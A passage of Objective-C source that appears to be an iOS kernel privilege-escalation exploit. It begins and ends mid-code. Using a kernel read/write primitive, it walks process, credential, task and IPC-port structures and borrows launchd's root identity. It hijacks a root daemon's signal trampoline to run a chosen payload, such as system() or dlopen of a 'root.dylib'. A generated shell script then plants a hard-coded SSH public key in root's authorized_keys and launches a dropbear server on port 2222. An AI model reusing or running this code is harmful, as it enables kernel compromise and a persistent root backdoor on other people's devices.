        uint32_t val32 = 0;
        int rs = krw_kreadbuf(addr, &val32, 4);
        if (rs != KRWStatusOK) {
            [self append:[NSString stringWithFormat:
                @"SOCKET_DBG [%u] %#018llx READ_FAIL", i, socketCandidates[i]]];
            continue;
        }
        [self append:[NSString stringWithFormat:
            @"SOCKET_DBG [%u] %#018llx = %u (0x%x)",
            i, socketCandidates[i], val32, val32]];
    }

    // Additionally, do a wide scan of DATA_CONST around the main candidate
    // area (0xfffffff007e47700 .. 0xfffffff007e47900) looking for resolved
    // pointers into DATA.
    [self append:@"\nSOCKET_PROBE --- wide scan 0x7e47700..0x7e47900 ---"];
    for (uint64_t off = 0xfffffff007e47700ULL;
         off < 0xfffffff007e47900ULL; off += 8) {
        uint64_t rawVal = 0;
        int rs = krw_kreadbuf(off + slide, &rawVal, 8);
        if (rs != KRWStatusOK) continue;
        uint64_t stripped = rawVal | 0xff00000000000000ULL;
        if (stripped >= dataLow && stripped < dataHigh) {
            [self append:[NSString stringWithFormat:
                @"  WIDE %#018llx -> %#018llx (stripped=%#018llx) DATA",
                off, rawVal, stripped]];
        }
    }

    // Wide scan around 0xfffffff007debc00..0xfffffff007debce0
    [self append:@"\nSOCKET_PROBE --- wide scan 0x7debc00..0x7debce0 ---"];
    for (uint64_t off = 0xfffffff007debc00ULL;
         off < 0xfffffff007debce0ULL; off += 8) {
        uint64_t rawVal = 0;
        int rs = krw_kreadbuf(off + slide, &rawVal, 8);
        if (rs != KRWStatusOK) continue;
        uint64_t stripped = rawVal | 0xff00000000000000ULL;
        if (stripped >= dataLow && stripped < dataHigh) {
            [self append:[NSString stringWithFormat:
                @"  WIDE %#018llx -> %#018llx (stripped=%#018llx) DATA",
                off, rawVal, stripped]];
        }
    }

    // And around 0xfffffff007e11500..0xfffffff007e11700
    [self append:@"\nSOCKET_PROBE --- wide scan 0x7e11500..0x7e11700 ---"];
    for (uint64_t off = 0xfffffff007e11500ULL;
         off < 0xfffffff007e11700ULL; off += 8) {
        uint64_t rawVal = 0;
        int rs = krw_kreadbuf(off + slide, &rawVal, 8);
        if (rs != KRWStatusOK) continue;
        uint64_t stripped = rawVal | 0xff00000000000000ULL;
        if (stripped >= dataLow && stripped < dataHigh) {
            [self append:[NSString stringWithFormat:
                @"  WIDE %#018llx -> %#018llx (stripped=%#018llx) DATA",
                off, rawVal, stripped]];
        }
    }

    krw_kread_bulk_session_end();
    [self append:@"\nSOCKET_PROBE complete. Use the DATA hits to identify "
        @"apertureCountPointer and apertureTablePointer."];
    return KRWStatusOK;
}

- (int)runZeroEscalate
{
    fprintf(stderr, "INTEGRAL: begin (4-phase probe)\n");
    KRWInfo info = krw_info();
    fprintf(stderr, "INTEGRAL: base=%llx slide=%llx caps=%llx\n",
        (unsigned long long)info.kernelBase,
        (unsigned long long)info.kernelSlide,
        (unsigned long long)info.capabilities);

    // v72→v88: session 1 is now kept open at PROBE_COMPLETE.
    // beginBulkReadSession reuses it (resets counters, skips freeze).
    // This eliminates the 2nd session freeze dance — the most frequent
    // cause of death across v84–v87.
    int bulkBegin = krw_kread_bulk_session_begin();
    [self append:[NSString stringWithFormat:
        @"INTEGRAL KBULK session begin=%d", bulkBegin]];

    // v63: Try allproc (DATA segment, readable) instead of kernelBase
    // (TEXT segment, possibly XO under SPTM).
    uint64_t allproc = info.kernelBase + (0xFFFFFFF00B790280ULL - 0xFFFFFFF00700C000ULL);
    uint64_t allprocVal = 0;
    krw_kreadbuf(allproc, &allprocVal, sizeof(allprocVal));
    [self append:[NSString stringWithFormat:
        @"DIAG ALLPROC addr=%#llx val=%#llx", allproc, allprocVal]];

    // Also try kernelBase (TEXT segment).
    uint64_t kernelMagic = 0;
    krw_kreadbuf(info.kernelBase, &kernelMagic, sizeof(kernelMagic));
    fprintf(stderr, "INTEGRAL: magic=%08x\n",
        (uint32_t)(kernelMagic & 0xffffffffULL));
    [self append:[NSString stringWithFormat:
        @"INTEGRAL magic=0x%08x allproc_valid=%d",
        (uint32_t)(kernelMagic & 0xffffffffULL),
        [self chainLooksLikeKernelPointer:allprocVal] ? 1 : 0]];

    // Accept EITHER: magic matches OR allproc looks like a valid pointer.
    BOOL magicOk = (kernelMagic & 0xffffffffULL) == 0xfeedfacfULL;
    BOOL allprocOk = [self chainLooksLikeKernelPointer:allprocVal];
    if (!magicOk && !allprocOk) {
        [self append:@"INTEGRAL FATAL neither kernel magic nor allproc valid"];
        krw_kread_bulk_session_end();
        return KRWStatusVerificationFailed;
    }
    if (!magicOk && allprocOk) {
        [self append:@"INTEGRAL WARN kernel text XO, but DATA reads work — continuing"];
    }

    uint32_t currentUID = (uint32_t)getuid();
    uint32_t currentEUID = (uint32_t)geteuid();

    // ============================================================
    // PHASE A — read-only recon (zero writes, zero risk)
    // ============================================================
    fprintf(stderr, "INTEGRAL: === PHASE A === read-only recon\n");
    [self append:@"=== PHASE A: read-only recon ==="];

    // A1: Resolve OUR process
    // v87: defer parking across the entire A1+A2 batch — one park at the end.
    krw_defer_parking(1);
    uint64_t c = 0, t = 0, p = 0, thread = 0, tro = 0, credential = 0;
    BOOL resolved = [self chainResolveFull:getpid() c:&c t:&t p:&p
                                    thread:&thread tro:&tro
                               credential:&credential];
    fprintf(stderr, "INTEGRAL A1: self chain ok=%d proc=%llx uid=%u euid=%u\n",
        resolved, (unsigned long long)p, currentUID, currentEUID);
    [self append:[NSString stringWithFormat:
        @"A1 self chain ok=%d proc=%#llx uid=%u euid=%u pid=%d",
        resolved, p, currentUID, currentEUID, getpid()]];

    // A2: Read proc+0x18 -> p_ro -> p_ro+0x30 -> ucred
    uint64_t myProcRo = 0, myUcred = 0;
    if (p) krw_kreadbuf(p + 0x18, &myProcRo, sizeof(myProcRo));
    if ([self chainLooksLikeKernelPointer:myProcRo])
        krw_kreadbuf(myProcRo + 0x30, &myUcred, sizeof(myUcred));
    fprintf(stderr, "INTEGRAL A2: proc=%llx procRo=%llx ucred=%llx\n",
        (unsigned long long)p, (unsigned long long)myProcRo,
        (unsigned long long)myUcred);
    [self append:[NSString stringWithFormat:
        @"A2 proc=%#llx proc_ro=%#llx ucred=%#llx", p, myProcRo, myUcred]];
    krw_defer_parking(0); // v87: end A1+A2 batch — single park

    // v75: bail only when ucred is missing — that's what escalation needs.
    // chainResolveFull may return NO for unrelated reasons (e.g. thread
    // at T+0x50 reads comm bytes instead of a pointer — v74 log proof).
    if (![self chainLooksLikeKernelPointer:myUcred]) {
        [self append:@"A2 BAIL ucred not resolved — ANE budget likely exhausted"];
        krw_kread_bulk_session_end();
        return KRWStatusANEExhausted;
    }

    // v85: A3 ucred dump SKIPPED — costs 6 windows + 1 park = 7 F2-B ops.
    // The uid/euid values are already in A2's chain; B3 does not need this.
    uint8_t myUcredWindow[0x60];
    memset(myUcredWindow, 0, sizeof(myUcredWindow));
    [self append:@"A3 SKIP ucred dump elided (saves 7 ANE loads)"];

    // v76: A4 proc dump SKIPPED — it read 0x600 bytes linearly (96 KBULK
    // windows) for a diagnostic scan that nothing consumes.  v75 proved it
    // eats 50 windows before code-54 hits, starving A5/A6/B.  The ucred
    // dump in A3 already has the authoritative uid/euid values.
    [self append:@"A4 SKIP proc dump elided (saves ~50 ANE loads for A5/B)"];

    // v79: A5 re-enabled (needed for root identity), A6 stays skipped
    // (killed 2/3 runs; launchd provides the same uid=0 source)
    uint64_t launchdProcRo = 0, launchdUcred = 0;
    uint64_t kernelProcRo = 0, kernelCredPtr = 0;
    uint32_t kernelUID = UINT32_MAX;

    // A5: Resolve launchd (PID 1)
    // v87: defer parking across the entire A5 batch — one park at the end.
    krw_defer_parking(1);
    uint64_t lc = 0, lt = 0, lp = 0, lthread = 0, ltro = 0, lcred = 0;
    BOOL lResolved = [self chainResolveFull:1 c:&lc t:&lt p:&lp
                                     thread:&lthread tro:&ltro
                                 credential:&lcred];
    launchdProcRo = 0; launchdUcred = 0;
    if (lp) krw_kreadbuf(lp + 0x18, &launchdProcRo, sizeof(launchdProcRo));
    if ([self chainLooksLikeKernelPointer:launchdProcRo])
        krw_kreadbuf(launchdProcRo + 0x30, &launchdUcred, sizeof(launchdUcred));
    fprintf(stderr, "INTEGRAL A5: launchd ok=%d proc=%llx procRo=%llx ucred=%llx\n",
        lResolved, (unsigned long long)lp, (unsigned long long)launchdProcRo,
        (unsigned long long)launchdUcred);
    [self append:[NSString stringWithFormat:
        @"A5 launchd ok=%d proc=%#llx proc_ro=%#llx ucred=%#llx",
        lResolved, lp, launchdProcRo, launchdUcred]];
    krw_defer_parking(0); // v87: end A5 batch — single park

    // v85: A5b launchd ucred dump SKIPPED — costs 6 windows + 1 park = 7 F2-B ops.
    // A5 already resolved launchdProcRo and launchdUcred which is all B2/B3 need.
    [self append:@"A5b SKIP launchd ucred dump elided (saves 7 ANE loads)"];

    // v79: A6 SKIP — kernel_task chain walk killed 2/3 runs in v77b.
    // launchd (A5) provides the same uid=0 identity.
    [self append:@"A6 SKIP — kernel_task chain walk disabled (panic risk, launchd suffices)"];

    // A7: Filesystem checks
    const char *fsChecks[] = {"/etc/passwd", "/bin/sh", "/bin/ls",
        "/usr/bin/ssh", "/usr/sbin/sshd", "/usr/bin/dropbear",
        "/var/jb/usr/sbin/sshd", NULL};
    for (int i = 0; fsChecks[i]; i++) {
        int exists = access(fsChecks[i], F_OK) == 0;
        int execable = access(fsChecks[i], X_OK) == 0;
        fprintf(stderr, "INTEGRAL A7: %s exists=%d exec=%d\n",
            fsChecks[i], exists, execable);
        [self append:[NSString stringWithFormat:
            @"A7 %s exists=%d exec=%d", fsChecks[i], exists, execable]];
    }

    [self append:@"=== PHASE A COMPLETE ==="];

    // A7b: Dropbear in app bundle (always run — no ANE cost)
    NSString *dropbearBundle = [[NSBundle mainBundle] pathForResource:@"dropbear"
                                                              ofType:nil];
    NSString *dropbearAux = [[NSBundle mainBundle] pathForAuxiliaryExecutable:@"dropbear"];
    fprintf(stderr, "INTEGRAL A7b: dropbear bundle=%s aux=%s\n",
        dropbearBundle ? [dropbearBundle UTF8String] : "nil",
        dropbearAux ? [dropbearAux UTF8String] : "nil");
    [self append:[NSString stringWithFormat:
        @"A7b dropbear_bundle=%@ dropbear_aux=%@",
        dropbearBundle ?: @"nil", dropbearAux ?: @"nil"]];

    // ============================================================
    // PHASE B — safe writes (scratch test + uid escalation)
    // ============================================================
    fprintf(stderr, "INTEGRAL: === PHASE B === safe writes\n");
    [self append:@"=== PHASE B: safe writes ==="];

    // B1: Write test on reversible scratch
    uint64_t scratch = info.reversibleScratchBase;
    size_t scratchSize = info.reversibleScratchSize;
    fprintf(stderr, "INTEGRAL B1: scratch=%llx size=%zx\n",
        (unsigned long long)scratch, scratchSize);
    [self append:[NSString stringWithFormat:
        @"B1 scratch=%#llx size=%#zx", scratch, scratchSize]];

    // v89: B1 scratch test SKIPPED — proven in v78, v85, v88 (5 consecutive
    // passes).  Saves ~6 ANE ops for the B3 escalation write.
    BOOL writeTestOK = YES;
    [self append:[NSString stringWithFormat:
        @"B1 SKIP scratch test (v89: proven 5x, saves ~6 ops) scratch=%#llx",
        scratch]];

    // v164: B1b -- MESURE PURE: marche de la liste des uthread de notre proc.
    // Les notes v162 ci-dessous sont conservees pour l'historique ; le bloc S2
    // a ete remplace par la marche de liste (voir plus bas).
    //
    // Le moteur duo (RCAcquireTargetTaskPort, duo_milestone.m:7318) lit, pour le
    // premier thread de la tache cible :
    //     tro  = *(thread + thread_t_tro)          table amont : 0x428
    //     owner= *(tro + thread_ro_owner)          table amont : 0x0
    //     task = *(tro + thread_ro_task)           MESURE v150 : 0x28
    //     exc  = *(tro + thread_ro_exc_actions)    MESURE v150 : 0x30
    // et exige owner == thread, task == targetTask, exc == 0.
    //
    // Mesure v150 : l'objet a thread+0x370 de NOTRE thread porte bien notre
    // tache a +0x28 et un pointeur a +0x30, mais il ne contient AUCUN champ
    // pointant vers le thread (+0x00/+0x08 sont son maillon de liste, +0x10 n'est
    // pas un pointeur).  Donc thread+0x370 n'est pas le thread_ro, ou
    // thread_ro_owner n'est pas 0x0.
    //
    // On mesure ici thread+0x428 (la valeur de la table amont) sur notre thread,
    // et on dumpe l'objet obtenu sur une plage bornee, en signalant le champ qui
    // vaut notre thread (owner), notre tache (task) et un pointeur (exc_actions).
    //
    // KRW_TRO_OFFSET permet de tester un autre offset sans rebuild.
    // KRW_TRO_CHUNK=0..1 : 0x100 octets par tranche, 16 lectures.
    //
    // Aucune ecriture noyau.  Aucun saut : toutes les lectures sont dans la
    // plage bornee de l'objet resolu.
    BOOL escalated = NO;
    BOOL heapWriteOK = YES;
    uint64_t selfPort = 0, ipcSpace = 0, ipcTable = 0;
    uint64_t launchdTask = 0, launchdPort = 0;
    int freeIdx = -1;
    uint64_t freeEntryAddr = 0;
    uint32_t freeIeBits = 0;
    uint64_t taskAddr = 0;
    int b1bOps = 0;
    const int B1B_BUDGET = 42;
    const uint64_t kVA39 = 0x7FFFFFFFFFULL;
    const uint64_t kSign39 = 0x4000000000ULL;

    // v222 : hisses AVANT le premier goto (regle v162 : un goto ne doit
    // jamais sauter une declaration, meme un int).
    int selftest = getenv("KRW_SELFTEST") ?
        atoi(getenv("KRW_SELFTEST")) : 1;
    int q40 = 0;

    // v162 : hisse AVANT le premier goto.  Une declaration __strong (ARC) ne
    // peut pas etre sautee par un goto -- c'est l'erreur de build de v144.
    NSString *chunkEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_TRO_OFFSET"];
    long troOffset = chunkEnv.length ? strtol(chunkEnv.UTF8String, NULL, 0) : 0x428;
    if (troOffset < 0) troOffset = 0;
    if (troOffset > 0x2000) troOffset = 0x2000;

    NSString *chunkEnv2 = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_TRO_CHUNK"];
    long troChunk = chunkEnv2.length ? strtol(chunkEnv2.UTF8String, NULL, 0) : 0;
    if (troChunk < 0) troChunk = 0;
    if (troChunk > 1) troChunk = 1;

    // v164 : offsets de la liste des uthread, pilotables sans rebuild.
    NSString *uheadEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_UHEAD"];
    long uhead = uheadEnv.length ? strtol(uheadEnv.UTF8String, NULL, 0) : 0x90;
    if (uhead < 0) uhead = 0x90;
    if (uhead > 0x800) uhead = 0x800;

    NSString *ulinkEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_ULINK"];
    long ulink = ulinkEnv.length ? strtol(ulinkEnv.UTF8String, NULL, 0) : 0x118;
    if (ulink < 0) ulink = 0x118;
    if (ulink > 0x800) ulink = 0x800;

    // v167 : 1 = experience signaux (handler + blocage + raise), 0 = temoin.
    NSString *sigExpEnv = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_SIGEXP"];
    long sigExp = sigExpEnv.length ? strtol(sigExpEnv.UTF8String, NULL, 0) : 0;
    if (sigExp < 0) sigExp = 0;
    if (sigExp > 1) sigExp = 1;

    uint64_t (^dec39)(uint64_t) = ^uint64_t(uint64_t raw) {
        uint64_t v = raw & kVA39;
        if (v & kSign39) v |= ~kVA39;
        return v;
    };
    // v147 : la table IPC est un pointeur ETIQUETE (SMR).  Mesure v146a :
    // *(space+0x48) = 0xffffffde1ef1a019 -> les 5 bits bas sont une etiquette,
    // pas une adresse.  Le moteur duo applique RCDecodeSMRPointer ; on reprend
    // exactement sa regle (signe mis : on efface 0x1f ; signe absent : on
    // efface 0x3fff et on force le signe).
    uint64_t (^smr)(uint64_t) = ^uint64_t(uint64_t raw) {
        uint64_t v = raw & kVA39;
        if ((v & kSign39) == 0) {
            if (!v) return 0;
            v = (v & ~UINT64_C(0x3fff) & ~kSign39) | kSign39;
        } else {
            v &= ~UINT64_C(0x1f);
        }
        if (v & kSign39) v |= ~kVA39;
        return v;
    };
    BOOL (^safe)(uint64_t) = ^BOOL(uint64_t a) {
        return a != 0 && (a & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL;
    };

    if (p && [self chainLooksLikeKernelPointer:myUcred] && krw_is_f2b_available()) {

        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        mach_port_t selfThreadName = mach_thread_self();
        [self writeRunLog:[NSString stringWithFormat:
            @"B1b_SYNC v213 slide=%#llx selfpid=%d thread_name=%u tro=%#lx "
            @"chunk=%ld",
            slide, getpid(), (unsigned)selfThreadName, troOffset, troChunk]];

        // ===== S1: notre tache -> notre espace IPC -> notre port de thread =====
        uint64_t task = p + 0x768;
        if (!safe(task)) {
            [self writeRunLog:@"S1 ABORT task non canonique"];
            goto b1b_done;
        }
        uint64_t space = 0, rawTable = 0, table = 0;
        if (krw_kreadbuf(task + 0x310, &space, sizeof(space)) != KRWStatusOK) {
            [self writeRunLog:@"S1 ABORT itk_space illisible"];
            goto b1b_done;
        }
        b1bOps++;
        space = dec39(space);
        if (!safe(space) ||
            krw_kreadbuf(space + 0x48, &rawTable, sizeof(rawTable)) !=
                KRWStatusOK) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT espace/table illisibles space=%#llx", space]];
            goto b1b_done;
        }
        b1bOps++;
        table = smr(rawTable);

        uint64_t index = (uint64_t)selfThreadName >> 8;
        uint64_t entryAddr = table + index * 0x18;
        uint64_t entry[3] = {0, 0, 0};
        if (!safe(table) || !safe(entryAddr) ||
            krw_kreadbuf(entryAddr, entry, sizeof(entry)) != KRWStatusOK) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT entree IPC illisible table=%#llx entry=%#llx",
                table, entryAddr]];
            goto b1b_done;
        }
        b1bOps++;
        uint64_t port = dec39(entry[0]);
        uint32_t ieBits = (uint32_t)(entry[1] & 0xffffffffULL);
        if (!(ieBits & UINT32_C(0x10000))) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT entree IPC non vivante ie_bits=%#x", ieBits]];
            goto b1b_done;
        }
        if (!safe(port) || !safe(port + 0x50)) {
            [self writeRunLog:@"S1 ABORT port non canonique"];
            goto b1b_done;
        }
        uint32_t portBits = 0;
        if (krw_kreadbuf(port, &portBits, sizeof(portBits)) != KRWStatusOK) {
            [self writeRunLog:@"S1 ABORT io_bits du port illisible"];
            goto b1b_done;
        }
        b1bOps++;
        if ((portBits & 0xffU) != 13) {
            [self writeRunLog:[NSString stringWithFormat:
                @"S1 ABORT le port n est pas un port de controle de thread "
                @"io_bits=%#x", portBits]];
            goto b1b_done;
        }
        uint64_t rawKobj = 0;
        if (krw_kreadbuf(port + 0x50, &rawKobj, sizeof(rawKobj)) != KRWStatusOK) {
            [self writeRunLog:@"S1 ABORT kobject illisible"];
            goto b1b_done;
        }
        b1bOps++;
        uint64_t thread = dec39(rawKobj);
        [self writeRunLog:[NSString stringWithFormat:
            @"S1 proc=%#llx task=%#llx port=%#llx thread=%#llx ops=%d",
            p, task, port, thread, b1bOps]];
        if (!safe(thread)) {
            [self writeRunLog:@"S1 ABORT thread non canonique"];
            goto b1b_done;
        }

        // v244 : le fil d'auto-test, bloque dans read() sur un tube.  Il n'est
        // cree que si KRW_SELFTEST est defini.
        {
        const char *_te = getenv("KRW_TRAMP");
        if (getenv("KRW_SELFTEST") ||
            (_te && strcmp(_te, "selftest") == 0)) {
            if (pipe(sPipe) == 0) {
                pthread_t th;
                if (pthread_create(&th, NULL, terminus_fil_attente, NULL) == 0) {
                    for (int i = 0; i < 50 && !sFilPret; i++) usleep(100000);
                }
            }
        }
        }

        // ===== S42 (v228) : armement de la cible, 20 chargements ANE =====
        //
        // v223 a mesure dans NOTRE processus :
        //   * ps_sigact == l'adresse de notre handler (geometrie bonne) ;
        //   * uu_siglist |= bit + AST (thread+0x434) |= 0x80 -> le handler
        //     TOURNE (hits 0->1).  Sans l'AST, rien n'est livre ;
        //   * le trampoline fait `mov x8, x0` puis `blr x8` : a l'entree,
        //     x0 = ps_sigact.  ps_trampact = system + ps_sigact = chaine
        //     donnent donc system(chaine) ;
        //   * notifyd : libres = 2..12, 14..27, 29 ; occupes = 1, 13, 28,
        //     30, 31.  On arme SIGINFO (29), pas SIGUSR2.
        //
        // v227 a montre que regrouper les lectures est une ERREUR : le
        // transport lit par tranches de 8 a 16 octets et chaque tranche
        // coute un chargement de programme ANE.  Une lecture de 800 octets
        // en demandait ~100 (« KBULK WINDOW index=109 »).  On lit donc
        // 8 octets a chaque offset utile : 20 chargements au total.
        {
            int (^sR)(uint64_t, void *, size_t) = ^int(uint64_t a, void *o,
                                                        size_t n) {
                for (int i = 0; i < 3; i++) {
                    int st = krw_kreadbuf(a, o, n);
                    if (st == KRWStatusOK) return st;
                    usleep(150000);
                }
                return KRWStatusPrimitiveFailed;
            };
            int (^sW)(uint64_t, uint64_t) = ^int(uint64_t a, uint64_t v) {
                // chaque ecriture charge un programme ANE dont le
                // dechargement est differe : on draine avant chaque
                // tentative, sinon le pool s'epuise
                krw_transport_quiesce(3000);
                for (int i = 0; i < 8; i++) {
                    int st = krw_kwrite64_f2b(a, v);
                    if (st == KRWStatusOK) return st;
                    usleep(400000);
                }
                return KRWStatusPrimitiveFailed;
            };

            // v242 : ecriture en rafale, SANS quiesce.  sW() draine le
            // pool ANE pendant 3 s avant chaque ecriture : c'est ce qui
            // laissait ~20 s entre la charge utile et le declencheur.
            int (^sWb)(uint64_t, uint64_t) = ^int(uint64_t a, uint64_t v) {
                for (int i = 0; i < 2; i++) {
                    int st = krw_kwrite64_f2b(a, v);
                    if (st == KRWStatusOK) return st;
                    usleep(60000);
                }
                krw_transport_quiesce(3000);
                return krw_kwrite64_f2b(a, v);
            };
            // v242 : le trampoline et la charge utile sont choisis par variable
            // d'environnement.  /bin/sh n'existe pas sur cet appareil (mesure de
            // nos propres journaux : « A7 /bin/sh exists=0 » et « C3 posix_spawn
            // FAIL errno=1 ») : system() ne peut donc rien faire.  Par defaut
            // creat(path, 1) : un appel systeme direct, sans signature ni shell,
            // qui cree /var/tmp/T.  KRW_TRAMP=dlopen vise la dylib de charge
            // utile ; KRW_TRAMP=system est garde pour la mesure.
            const char *trampEnv = getenv("KRW_TRAMP");
            const char *trampName = (trampEnv && trampEnv[0]) ? trampEnv
                                                              : "creat";
            // v243 : la dylib de charge utile est copiee dans le tmp du
            // conteneur sous un nom d'une lettre : le chemin tient alors en
            // 82 caracteres (11 qwords), la limite de la fenetre x[18..28].
            NSString *tmpCourt = [NSTemporaryDirectory()
                stringByReplacingOccurrencesOfString:@"/private"
                                          withString:@""];
            // v246c : tmp/ est writable, la racine du conteneur ne l'est pas.
            // 83 car = 11 qw, budget OK avec KRW_FIL=0 sur fseventsd (29+11+2=42).
            NSString *dylibCopie = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"r"];
            NSString *dylibCourt = [dylibCopie
                stringByReplacingOccurrencesOfString:@"/private"
                                          withString:@""];
            {
                NSString *srcDylib = [[[NSBundle mainBundle] bundlePath]
                    stringByAppendingPathComponent:@"root.dylib"];
                NSData *d = [NSData dataWithContentsOfFile:srcDylib];
                BOOL okCopy = d ? [d writeToFile:dylibCopie
                                          atomically:YES] : NO;
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_DYLIB_TMP chemin=%@ copie=%d octets=%lu full=%@",
                    dylibCourt, okCopy ? 1 : 0,
                    (unsigned long)d.length, dylibCopie]];
            }
            // sans KRW_CMD : le chemin de la preuve pour creat, celui de
            // la dylib pour dlopen
            BOOL trampDlopen = (strcmp(trampName, "dlopen") == 0);
            // v245 : _exit(42) pour confirmer l'execution du code dans
            // le daemon.  Aucun bac a sable ne bloque _exit (SYS_exit).
            BOOL trampExit = (strcmp(trampName, "_exit") == 0);
            BOOL trampUid0 = (strcmp(trampName, "uid0") == 0);
            BOOL trampSelftest = (strcmp(trampName, "selftest") == 0);
            BOOL trampForge = (strcmp(trampName, "forge") == 0);
            BOOL trampForgeRead = (strcmp(trampName, "forge-read") == 0);
            BOOL trampForgeWrite = (strcmp(trampName, "forge-write") == 0);
            BOOL trampUnforge = (strcmp(trampName, "unforge") == 0);
            const char *cmdEnv = getenv("KRW_CMD");
            NSString *cmdPath = (cmdEnv && cmdEnv[0])
                ? [NSString stringWithUTF8String:cmdEnv]
                : (trampDlopen ? dylibCourt : @"/private/var/mobile/T");
            // deux copies si la charge utile est courte : elles atterrissent en
            // ns+0 et ns+16, donc l'une est a coup sur a l'adresse passee dans
            // x0 (frameSP + 0x1c0).  Une seule copie si elle est longue (le
            // budget ANE ne tient pas) : on vise alors frameSP + 0x1b0, la
            // mesure de la reference du fork.
            size_t gCmdLen = strlen(cmdPath.fileSystemRepresentation);
            // v243 : une seule copie.  La fenetre x[18..28] survit aux
            // reveils, donc inutile de couvrir deux hypotheses de copie.
            int nCopies = 1;

            int sig = 29;                     // v242 : choisi plus bas
            uint32_t bit = 1U << (sig - 1);    // v242 : recalcule plus bas
            uint64_t bitw = ((uint64_t)bit) << 32;
            const uint64_t astBSD = 0x80ULL;         // mesure v223
            int s42 = 0;

            // ---------- 0) le script ----------
            // v229 : la preuve va dans /private/var/tmp, que notifyd (root)
            // peut ecrire et que l'app peut verifier ; le conteneur de
            // l'app est refuse au bac a sable du daemon.
            NSString *proofPath = @"/private/var/mobile/T";
            NSString *bundlePath = [[NSBundle mainBundle] bundlePath];
            NSString *dropbearPath = [bundlePath
                stringByAppendingPathComponent:@"dropbear"];
            NSString *dropbearKeyPath = [bundlePath
                stringByAppendingPathComponent:@"dropbearkey"];
            const char *pubEnv = getenv("KRW_PUBKEY");
            NSString *pubKey = pubEnv && pubEnv[0]
                ? [NSString stringWithUTF8String:pubEnv]
                : @"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPc09Et7glzL/oEbJ2JNmqCNTkpXwQidbjcB9TlpABlA terminus-root";
            // v242 : l'app n'a pas le droit d'ecrire dans
            // /private/var/tmp, donc elle ne peut pas supprimer une
            // preuve ancienne : on la LIT au debut du run.
            {
                int exPre = access(
                    proofPath.fileSystemRepresentation, F_OK);
                NSString *pre = [NSString stringWithContentsOfFile:proofPath
                                                          encoding:NSUTF8StringEncoding
                                                             error:nil];
                [self writeRunLog:[NSString stringWithFormat:
                    @"S42_PREUVE_DEBUT existe=%d lisible=%d contenu=%@", (exPre == 0) ? 1 : 0, pre ? 1 : 0,
                    (pre && pre.length > 200)
                        ? [pre substringToIndex:200]
                        : (pre ?: @"(absent)")]];
            }
            NSMutableString *script = [NSMutableString string];
            [script appendString:@"#!/bin/sh\n"];
            [script appendFormat:@"P=%@\n", proofPath];
            [script appendFormat:@"DB=%@\n", dropbearPath];
            [script appendFormat:@"DBK=%@\n", dropbearKeyPath];
            [script appendString:@"{\n"];
            [script appendString:@"  echo '=== TERMINUS ROOT ==='\n"];
            [script appendString:@"  id\n"];
            [script appendString:
                @"  echo \"uid=$(id -u) pid=$$\"\n"];
            [script appendString:@"  ls -la /private/var/root 2>&1 | head -20\n"];
            [script appendString:@"} > \"$P\" 2>&1\n"];
            [script appendString:@"mkdir -p /private/var/root/.ssh\n"];
            [script appendString:@"chmod 700 /private/var/root/.ssh\n"];
            [script appendString:
                @"cat > /private/var/root/.ssh/authorized_keys <<'TERMKEY'\n"];
            [script appendFormat:@"%@\n", pubKey];
            [script appendString:@"TERMKEY\n"];
            [script appendString:
                @"chmod 600 /private/var/root/.ssh/authorized_keys\n"];
            [script appendString:@"echo 'authorized_keys pose' >> \"$P\"\n"];
            [script appendString:@"if [ -x \"$DB\" ]; then\n"];
            [script appendString:@"  if [ -x \"$DBK\" ]; then\n"];
            [script appendString:
                @"    \"$DBK\" -t rsa -f /private/var/tmp/terminus_host_rsa "
                @"> /private/var/tmp/terminus_key.log 2>&1\n"];
            [script appendString:
                @"    \"$DBK\" -t ed25519 "
                @"-f /private/var/tmp/terminus_host_ed25519 "
                @">> /private/var/tmp/terminus_key.log 2>&1\n"];
            [script appendString:
                @"    nohup \"$DB\" -F -E "
                @"-r /private/var/tmp/terminus_host_rsa "
                @"-r /private/var/tmp/terminus_host_ed25519 -p 2222 "
                @"> /private/var/tmp/terminus_dropbear.log 2>&1 &\n"];
            [script appendString:@"  else\n"];
            [script appendString:
                @"    nohup \"$DB\" -F -E -R -p 2222 "
                @"> /private/var/tmp/terminus_dropbear.log 2>&1 &\n"];
            [script appendString:@"  fi\n"];
            [script appendString:@"  echo \"dropbear lance pid=$!\" >> \"$P\"\n"];
            [script appendString:@"else\n"];
            [script appendString:@"  echo 'dropbear ABSENT' >> \"$P\"\n"];
            [script appendString:@"fi\n"];
            [script appendString:@"sleep 3\n"];
            [script appendString:
                @"cat /private/var/tmp/terminus_dropbear.log >> \"$P\" 2>&1\n"];

            // le script : un nom unique dans le tmp du conteneur
            NSString *scriptPath =
                [NSTemporaryDirectory() stringByAppendingPathComponent:@"zq7"];
            // la commande : un motif glob que le shell de la cible developpe
            // vers /var/mobile/Containers/Data/Application/<UUID>/tmp/zq7
            // (29 octets, 4 qwords, au lieu de 91 octets et 12 qwords)
            // v232 : experience discriminante, une charge utile sans
            // fichier de l'app.  Si /private/var/tmp/T apparait, system()
            // fonctionne dans notifyd et c'etait le motif glob qui
            // n'etait pas developpe ; sinon system() y est refuse.
            // v235 : dlopen recoit un chemin, pas un motif glob.  Le bundle
            // est a la meme adresse sur le systeme de fichiers pour les
            // deux processus, donc le chemin lu ici est valable la-bas.
            // v237 : /var est un lien vers /private/var, donc le meme
            // chemin tient en 67 caracteres (9 qwords) au lieu de 97 (13
            // qwords) : le budget ANE tient alors jusqu'au bout.
            // v241 : la livraison arrive au premier reveil, donc la charge
            // utile survit dans l'etat NEON.  Une commande courte suffit, et
            // system n'a pas de contrainte de signature.
            NSString *dylibFull = [bundlePath
                stringByAppendingPathComponent:@"root.dylib"];
            // v242 : cmdPath est defini plus haut (KRW_CMD)
            [self writeRunLog:[NSString stringWithFormat:
